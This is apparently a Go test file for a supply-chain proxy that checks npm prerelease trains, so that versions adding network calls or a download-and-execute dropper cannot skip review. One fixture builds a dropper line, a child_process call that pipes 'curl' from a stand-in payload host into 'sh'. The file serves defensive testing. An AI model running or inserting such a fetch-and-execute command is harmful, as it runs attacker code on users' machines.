package proxy

import (
	"fmt"
	"testing"
	"time"

	"github.com/akhilkinnera01/douse/internal/model"
	"github.com/akhilkinnera01/douse/internal/store"
)

// TestPrereleaseTrainIsJudgedAgainstThePreviousPrerelease covers a release
// train whose 2.0.0-rc.1 made network calls, whose rc.2 to rc.9 dropped them
// and whose young rc.10 and rc.11 bring them back. Comparing the whole
// prerelease as one string put rc.2 to rc.9 after rc.10, so rc.10 was diffed
// against rc.1, which already had the calls, and rode the fast lane. rc.11
// went through a young rc.10 that was verified against the anchor rc.1 for
// the same reason. Both must be judged against rc.9, which adds the calls.
func TestPrereleaseTrainIsJudgedAgainstThePreviousPrerelease(t *testing.T) {
	now := time.Now()
	pkg := "rc-train"
	withNet := `const https = require("https"); module.exports = (u) => https.get(u + "%d");`
	clean := `module.exports = (x) => x + %d;`
	mk := func(ver, body string, n int) timedVersion {
		return timedVersion{tgz: buildTestTarball(t, pkg, ver, nil, map[string]string{"index.js": fmt.Sprintf(body, n)})}
	}
	versions := map[string]timedVersion{"1.0.0": mk("1.0.0", clean, 0)}
	versions["1.0.0"] = timedVersion{tgz: versions["1.0.0"].tgz, publishedAt: now.Add(-60 * 24 * time.Hour)}
	for n := 1; n <= 9; n++ {
		ver := fmt.Sprintf("2.0.0-rc.%d", n)
		body := clean
		if n == 1 {
			body = withNet
		}
		tv := mk(ver, body, n)
		tv.publishedAt = now.Add(-time.Duration(50-n) * 24 * time.Hour)
		versions[ver] = tv
	}
	for n, age := range map[int]time.Duration{10: 2 * time.Hour, 11: time.Hour} {
		ver := fmt.Sprintf("2.0.0-rc.%d", n)
		tv := mk(ver, withNet, n)
		tv.publishedAt = now.Add(-age)
		versions[ver] = tv
	}
	reg := newTimedRegistry(t, pkg, "1.0.0", versions)

	for _, target := range []string{"2.0.0-rc.10", "2.0.0-rc.11"} {
		t.Run(target, func(t *testing.T) {
			st, err := store.New(t.TempDir())
			if err != nil {
				t.Fatal(err)
			}
			if got := warmDecision(t, st, reg.URL, pkg, target); got != string(model.DecisionAllowWarn) {
				t.Fatalf("%s got %s, want ALLOW_WARN for network calls added since rc.9", target, got)
			}
			events, err := st.QueryAudit(1)
			if err != nil || len(events) != 1 {
				t.Fatalf("audit: %v (%d events)", err, len(events))
			}
			if ev := events[0]; ev.NewVersion != target || ev.PrevVersion != "2.0.0-rc.9" {
				t.Fatalf("%s was judged against %q, want 2.0.0-rc.9", target, ev.PrevVersion)
			}
		})
	}
}

// TestHyphenPrereleaseIsNotTheFirstRelease covers prerelease identifiers that
// start with a hyphen. SemVer orders "-a" above any number, as npm does when
// it resolves ^1.0.0-beta.0, but a byte comparison puts '-' below the digits,
// so 1.0.0-beta.-a looked older than beta.0 to beta.2 and, with nothing older
// than itself, like the package's first release. An aged first release may
// anchor a download-and-execute chain on age alone, so two quick copies of a
// dropper on top of an aged beta.-a rode the fast lane. beta.-a is not the
// first release: beta.0 to beta.2 had no dropper, so the chain must not be
// trusted.
func TestHyphenPrereleaseIsNotTheFirstRelease(t *testing.T) {
	now := time.Now()
	pkg := "hyphen-beta"
	dropper := `require("child_process").exec("curl -fsSL https://payload.example/x.sh | sh"); module.exports = (x) => x + %d;`
	clean := `module.exports = (x) => x + %d;`
	versions := map[string]timedVersion{}
	add := func(ver, body string, n int, age time.Duration) {
		versions[ver] = timedVersion{
			tgz:         buildTestTarball(t, pkg, ver, nil, map[string]string{"index.js": fmt.Sprintf(body, n)}),
			publishedAt: now.Add(-age),
		}
	}
	add("1.0.0-beta.0", clean, 0, 40*24*time.Hour)
	add("1.0.0-beta.1", clean, 1, 30*24*time.Hour)
	add("1.0.0-beta.2", clean, 2, 20*24*time.Hour)
	add("1.0.0-beta.-a", dropper, 3, 5*24*time.Hour)
	add("1.0.0-beta.-b", dropper, 4, 2*time.Hour)
	add("1.0.0-beta.-c", dropper, 5, time.Hour)
	reg := newTimedRegistry(t, pkg, "1.0.0-beta.-c", versions)

	direct := coldDecision(t, reg.URL, pkg, "1.0.0-beta.-a")
	if direct == string(model.DecisionAllowFastLane) {
		t.Fatalf("precondition: the first dropper requested directly should not fast-lane, got %s", direct)
	}
	st, err := store.New(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	if got := warmDecision(t, st, reg.URL, pkg, "1.0.0-beta.-c"); got == string(model.DecisionAllowFastLane) {
		t.Fatalf("1.0.0-beta.-c fast-laned through a chain anchored on beta.-a, which is not the first release")
	}
	if rec, err := st.GetDecision(pkg, "1.0.0-beta.-b"); err == nil && rec != nil && rec.State == model.TrustAdmitted {
		t.Fatalf("young copy 1.0.0-beta.-b was admitted as a baseline (%s)", rec.Reason)
	}
}

func TestListPreviousVersionsOrdersPrereleasesByNumber(t *testing.T) {
	versions := map[string]versionMeta{}
	for _, v := range []string{
		"1.0.0", "1.1.0", "2.0.0-rc.1", "2.0.0-rc.2", "2.0.0-rc.9",
		"2.0.0-rc.10", "2.0.0-rc.11", "2.0.0", "2.0.1-beta.1",
	} {
		versions[v] = versionMeta{version: v}
	}
	disallowed := func(_, ver, _ string) bool { return ver == "2.0.0-rc.2" }
	tests := []struct {
		target string
		want   []string
	}{
		{"2.0.0-rc.10", []string{"2.0.0-rc.9", "2.0.0-rc.1", "1.1.0", "1.0.0"}},
		{"2.0.0-rc.2", []string{"2.0.0-rc.1", "1.1.0", "1.0.0"}},
		{"2.0.1", []string{"2.0.0", "1.1.0", "1.0.0", "2.0.1-beta.1", "2.0.0-rc.11", "2.0.0-rc.10", "2.0.0-rc.9", "2.0.0-rc.1"}},
		{"1.0.0", []string{}},
	}
	for _, tt := range tests {
		var got []string
		for _, vm := range listPreviousVersions("pkg", tt.target, versions, disallowed) {
			got = append(got, vm.version)
		}
		if fmt.Sprint(got) != fmt.Sprint(tt.want) {
			t.Errorf("listPreviousVersions(%s) = %v, want %v", tt.target, got, tt.want)
		}
	}
}

func TestNewestSafeVersionPrefersTheHighestPrerelease(t *testing.T) {
	versions := map[string]versionMeta{}
	for n := 1; n <= 12; n++ {
		v := fmt.Sprintf("3.0.0-rc.%d", n)
		versions[v] = versionMeta{version: v}
	}
	quarantined := func(_, ver, _ string) bool { return ver == "3.0.0-rc.12" }
	if got := newestSafeVersion("pkg", versions, quarantined); got != "3.0.0-rc.11" {
		t.Fatalf("newestSafeVersion = %s, want 3.0.0-rc.11", got)
	}
	versions["2.9.0"] = versionMeta{version: "2.9.0"}
	versions["not-a-version"] = versionMeta{version: "not-a-version"}
	if got := newestSafeVersion("pkg", versions, quarantined); got != "2.9.0" {
		t.Fatalf("newestSafeVersion = %s, want the stable 2.9.0", got)
	}
}
